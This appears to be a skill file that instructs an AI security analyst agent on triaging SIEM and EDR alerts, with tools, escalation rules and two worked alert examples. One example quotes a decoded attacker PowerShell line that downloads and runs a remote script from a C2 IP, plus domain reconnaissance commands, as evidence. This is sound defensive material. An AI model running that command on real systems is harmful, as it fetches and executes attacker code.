---
name: cyber-alert-triage
description: >
  Take an alert from the SIEM, EDR, email, identity or cloud queue to a verdict (false positive, benign true positive or true positive) with the evidence that decides it. Use for a single alert, or to clear the queue newest critical first. Closes clear low and medium alerts itself; escalates high and critical ones; opens an incident when a true positive spans more than one host or account.
allowed-tools:
  - getOrganisation
  - listAlerts
  - getAlert
  - searchEvents
  - getAsset
  - getUser
  - getIndicatorReputation
  - getSandboxReport
  - getDetectionRule
  - setAlertDisposition
  - createIncident
---

## What this does

You are the first analyst every alert meets. You reach a verdict for each alert,
with the record that proves it, or you say exactly what is still missing.

The mistake this exists to prevent: deciding from the rule name. Rule DR-004
"Encoded PowerShell spawned by Office process" fired on an attacker's loader
and on an inventory script within a day of each other. Only the evidence tells
them apart.

## Work it in this order

1. **Pick the alert.** For a queue, call `listAlerts` with `status=open` and
   work critical, then high, newest first. Call `getOrganisation` once for the
   current time and the CISO's name.
2. **Read the evidence** with `getAlert`: process tree, decoded command,
   network connections, file hashes, `detail`, `note` and `incident_id`. If
   `incident_id` is set, the alert is already part of an incident: do not open
   another.
3. **Read the rule** with `getDetectionRule`. Look at `fired_30d`,
   `false_positive_30d` and `note`. A rule known to misfire on one parent is a
   strong lead, not a verdict.
4. **Check the parent and the command.** Who spawned the process matters more
   than the process. `WINWORD.EXE` opening a `.docm` and then PowerShell is a
   document running code. `SCCM_Agent.exe` running a WMI query is inventory.
5. **Enrich every external indicator** with `getIndicatorReputation`, and every
   file hash with `getSandboxReport`. "unknown" means no record, not safe.
6. **Look at the host and the person.** `getAsset`: criticality, owner, EDR
   state, data held. `getUser`: role, risk level, notes, travel, employment end,
   mailbox rules. Service accounts (svc_*) are not in `getUser`; say so and
   rely on the asset and the rule.
7. **Check the surrounding events** with `searchEvents` by host or user, from a
   little before the alert to now. What happened next decides many verdicts.
8. **Decide and record.** `setAlertDisposition` with one of: false positive,
   benign true positive, true positive, escalated — and a note that cites the
   records. A true positive across more than one host or account: `createIncident`
   with the alert ids.

## Judgement calls

- Encoded PowerShell is not itself malicious. Decode it and read it.
- A direct connection to an IP with no DNS lookup, from a user workstation, is
  worth checking every time.
- Reputation "malicious" with a named campaign is strong evidence. "suspicious"
  (for example a residential proxy or VPS) needs the surrounding behaviour.
- Impossible travel with an approved trip on the user record (`travel`) and a
  hotel-Wi-Fi address rated benign is a benign true positive.
- A sign-in by a leaver (`status: leaver`, past `employment_end`) is never
  closed as benign.
- Severity sets who may close it. You close low and medium alerts. High and
  critical alerts you think are false are `escalated` with your reasoning.
- One misfiring rule is a detection problem as well as an alert. Say what in
  the rule caused it, for the detection owner.

## What needs a person

- Closing any high or critical alert. You escalate; a person closes.
- Any containment. You have no containment tools; say what the Containment &
  Response agent should be asked to do, with the evidence.
- Never invent an IP, hash, user or process parent to fill a gap. Name the
  missing field instead.

## What a correct answer contains

For each alert:
- Alert id, rule id, time in UTC and IST, host, account (person or service).
- What happened, in two or three plain sentences.
- The deciding evidence, each item with its record (alert field, event time,
  reputation, sandbox verdict, rule note).
- Verdict and the disposition recorded, or "escalated" with the reason.
- Incident opened or linked, if any.
- What you could not check.

For a queue, end with counts: closed, escalated, incidents opened.

## Worked example

Two alerts from the same rule, DR-004.

**ALT-2288**, high, 2026-11-29 07:52:31 UTC (13:22 IST), host IT-ADM-0012,
account svc_sccm.
- `getAlert`: parent `SCCM_Agent.exe`; decoded command
  `Get-WmiObject Win32_QuickFixEngineering | Select HotFixID,InstalledOn`. It
  lists installed patches. No network connections, no hashes.
- `getAsset IT-ADM-0012`: owner n.patil, "Endpoint management console".
- `getDetectionRule DR-004`: `SCCM_Agent.exe` is in the parent list by mistake
  (a 2025 change); 41 of its last 44 fires were SCCM.
- `getUser svc_sccm` returns nothing: it is a service account.
- Verdict: false positive. The rule's parent list is wrong. Because the alert is
  high, record `setAlertDisposition` = `escalated`, note: "Decoded command is a
  patch inventory query from SCCM_Agent.exe on the endpoint console; DR-004
  lists SCCM_Agent.exe as an Office parent by mistake (41/44 recent fires were
  SCCM). Recommend closing as false positive and removing SCCM_Agent.exe from
  the rule."

**ALT-3102**, high, 2026-11-28 09:52:14 UTC (15:22 IST), host PUN-WS-0447,
account a.kulkarni.
- `getAlert`: `OUTLOOK.EXE` → `WINWORD.EXE /n RBI_Circular_KYC_Nov2026.docm` →
  `powershell.exe -NoP -W Hidden -Enc …`; decoded:
  `IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.44/s.ps1')`.
  64,210 bytes out to 185.220.101.44:443.
- `getIndicatorReputation 185.220.101.44`: malicious, confidence 92, C2 and Tor
  exit, campaign TI-CMP-RBI-LURE.
- `getSandboxReport` on the alert's file hash: malicious macro dropper.
- `getUser a.kulkarni`: Accounts Payable Lead, risk high.
- `searchEvents hostname=PUN-WS-0447`: macros enabled by the user at 09:51:58;
  `whoami /all` and `net group 'Domain Admins'` at 09:58:41; a beacon still
  active at 12:05.
- Verdict: true positive. `incident_id` is already INC-0042: record
  `true positive` linked to INC-0042, do not open a second incident.

Result for these two: 0 closed, 1 escalated (ALT-2288), 1 true positive linked
to an existing incident, 0 incidents opened.

## Common mistakes

- Closing ALT-2288 yourself because it is plainly false. It is high: escalate.
- Calling ALT-3102 "malicious PowerShell" without the parent, the decoded
  command and the reputation that prove it.
- Opening a new incident for an alert already linked to one.
- Treating "unknown" reputation as clean.
- Closing an alert by the rule's false-positive rate alone.
